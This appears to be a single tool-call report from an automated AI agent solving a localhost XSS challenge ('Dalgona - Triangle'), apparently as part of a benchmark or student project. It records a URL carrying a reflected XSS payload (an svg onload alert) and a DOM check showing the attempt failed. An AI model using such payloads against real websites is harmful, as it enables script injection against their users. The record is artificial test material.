# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Call ID**: 3N54i5uq9ekpkII6DYmTUIYEec6
- **Identifier**: browser_check_dom

## Parameters

### Parsed Parameters (YAML)

``````````yaml
headless: "no"
js: 'JSON.stringify({url:location.href, title:document.title, svgTags:document.querySelectorAll(''svg'').length, inputValue:(document.querySelector(''input[name=name]'')||{}).value, hasDialogHandler: typeof window.__alerts, bodyText:document.body.innerText.slice(0,200)})'
op: eval
runtime_id: e0702045-62be-4821-bb79-64b6993ba795
session: xss-A
timeout: 20
``````````

## Execution Result Preview

``````````
RESULT:
{
  "operation": "eval",
  "operation_status": "completed",
  "retryable": false,
  "session": "xss-A"
}

OBSERVATIONS:
[info] eval result:
{"url":"http://127.0.0.1:33078/page?name=%22%3E%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E","title":"Dalgona - Triangle","svgTags":1,"inputValue":"","hasDialogHandler":"object","bodyText":"\nFailed! Try again!"}
[info] TIP: If the result contains CSS selectors (e.g. input[name='username'], #login-btn), use them directly:
[info]   op=fill target='input[name=username]' value='admin'
[info]   op=click target='button[type=submit]'
[info]   Or do everything in a single op=eval call: fill fields + click submit via JS for maximum efficiency.


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-101647_pid1412471/aispace/1_session_20261206_0bc60/task_plan-task4e011ab6-7456-4367-963c-6b84fc4ae339_构造可执行_payload_并在浏览器中验证执行/tool_calls/6_use_browser_browser_check_dom/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-101647_pid1412471/aispace/1_session_20261206_0bc60/task_plan-task4e011ab6-7456-4367-963c-6b84fc4ae339_构造可执行_payload_并在浏览器中验证执行/tool_calls/6_use_browser_browser_check_dom/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-101647_pid1412471/aispace/1_session_20261206_0bc60/task_plan-task4e011ab6-7456-4367-963c-6b84fc4ae339_构造可执行_payload_并在浏览器中验证执行/tool_calls/6_use_browser_browser_check_dom/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-101647_pid1412471/aispace/1_session_20261206_0bc60/task_plan-task4e011ab6-7456-4367-963c-6b84fc4ae339_构造可执行_payload_并在浏览器中验证执行/tool_calls/6_use_browser_browser_check_dom/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-101647_pid1412471/aispace/1_session_20261206_0bc60/task_plan-task4e011ab6-7456-4367-963c-6b84fc4ae339_构造可执行_payload_并在浏览器中验证执行/tool_calls/6_use_browser_browser_check_dom/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-101647_pid1412471/aispace/1_session_20261206_0bc60/task_plan-task4e011ab6-7456-4367-963c-6b84fc4ae339_构造可执行_payload_并在浏览器中验证执行/tool_calls/6_use_browser_browser_check_dom/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-101647_pid1412471/aispace/1_session_20261206_0bc60/task_plan-task4e011ab6-7456-4367-963c-6b84fc4ae339_构造可执行_payload_并在浏览器中验证执行/tool_calls/6_use_browser_browser_check_dom/manifest.json)
